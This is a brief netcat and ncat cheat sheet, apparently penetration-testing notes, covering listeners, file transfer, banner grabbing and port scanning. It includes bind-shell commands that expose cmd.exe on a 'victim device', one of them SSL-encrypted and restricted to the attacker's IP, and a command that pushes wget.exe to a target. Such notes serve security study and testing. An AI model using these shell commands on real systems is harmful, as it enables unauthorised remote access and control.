# Netcat General Usage

Netcat Syntax:
 nc -nv  10.0.0.22 110  (for scanning)

Setting up a listener:
 nc -nlvp 4444

Connecting to a listener:
 nc -nv 10.0.0.22 4444

Receiving a file into an executable:
 -nlvp 4444 > incoming.exe

Pushing a file:
 nc -nv 10.0.0.22 4444 < /usr/share/windows-binaries/wget.exe

Netcat Bind Shell
 nc -nlvp 4444 -e cmd.exe (on victim device)
 nc -nv 10.0.0.22 4444 (on attacker box)


# Netcat For Scanning Purposes
 Web banner grabbing
 
 nc 192.168.1.203 80 GET HTTP 1/1
 
 Port Scanning with nc

 nc -v -z -n -w 1 192.168.1.2 1-6000

# ncat (has encryption capabilities)

 ncat bind shell with encryption
 
-victim
 ncat -lvp 4444 -e cmd.exe --allow (attacker IP) --ssl

-attacker
 ncat -v (victim IP) 4444 --ssl
